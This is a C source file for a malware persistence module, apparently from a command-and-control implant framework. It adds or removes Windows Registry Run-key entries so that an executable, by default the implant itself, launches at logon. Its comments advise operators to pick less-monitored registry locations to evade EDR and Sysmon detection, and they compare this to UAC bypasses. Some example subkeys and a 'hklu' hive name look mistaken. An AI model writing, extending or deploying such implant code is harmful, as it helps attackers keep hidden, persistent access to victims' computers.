#include "../../module_interface.h"

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "persist_registry",
    .description = "Registry Run key persistence (HKCU or HKLM)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Args: "<add|remove> <hkcu|hklm> <value_name> [exe_path] [subkey]"
//
// `subkey` lets the operator pick a less-monitored location than the
// default `...\Run` (review #25). EDR and Sysmon watch the canonical
// Run key hard; falling off the beaten path is the same idea as the
// UAC bypasses — pay the same maintenance cost (Sysmon config) but
// avoid the easy detections. Useful examples:
//
//   persist_registry add hkcu UpdateSvc C:\\svc.exe "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Shell Folders"
//   persist_registry add hklu UpdateSvc C:\\svc.exe "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell"
//
// A bad subkey is rejected up front rather than failing partway through
// the write (we use `RegOpenKeyEx` not `RegCreateKeyEx` for the parent
// path, so a typo can't accidentally *create* a new registry location
// the operator didn't intend).
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <add|remove> <hkcu|hklm> <value_name> [exe_path] [subkey]";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[1024];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *action = strtok(input, " ");
    char *hive   = strtok(NULL, " ");
    char *name   = strtok(NULL, " ");
    char *path   = strtok(NULL, " ");
    char *subkey_custom = strtok(NULL, "");

    if (!action || !hive || !name) {
        const char* err = "usage: <add|remove> <hkcu|hklm> <value_name> [exe_path] [subkey]";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Reject path-traversal in subkey — we open existing, not create, so
    // a ".." segment can't create a new key off the documented root.
    if (subkey_custom && strstr(subkey_custom, "..")) {
        const char* err = "subkey must not contain '..'";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    HKEY root = (_stricmp(hive, "hklm") == 0) ? HKEY_LOCAL_MACHINE : HKEY_CURRENT_USER;
    const char* subkey = subkey_custom ? subkey_custom
                                       : "Software\\Microsoft\\Windows\\CurrentVersion\\Run";

    if (_stricmp(action, "add") == 0) {
        if (!path) {
            char self_path[MAX_PATH];
            GetModuleFileNameA(NULL, self_path, sizeof(self_path));
            path = self_path;
        }

        HKEY hKey;
        LONG res = RegOpenKeyExA(root, subkey, 0, KEY_SET_VALUE, &hKey);
        if (res != ERROR_SUCCESS) {
            const char* err = "RegOpenKeyEx failed (need admin for HKLM)";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        res = RegSetValueExA(hKey, name, 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
        RegCloseKey(hKey);

        if (res != ERROR_SUCCESS) {
            const char* err = "RegSetValueEx failed";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        char result[512];
        int len = wsprintfA(result, "added Run key: %s\\%s\\%s = %s",
                           (_stricmp(hive, "hklm") == 0) ? "HKLM" : "HKCU", subkey, name, path);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(action, "remove") == 0) {
        HKEY hKey;
        LONG res = RegOpenKeyExA(root, subkey, 0, KEY_SET_VALUE, &hKey);
        if (res != ERROR_SUCCESS) {
            const char* err = "RegOpenKeyEx failed";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        RegDeleteValueA(hKey, name);
        RegCloseKey(hKey);

        char result[256];
        int len = wsprintfA(result, "removed Run key: %s", name);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;
    }

    const char* err = "unknown action (use add or remove)";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
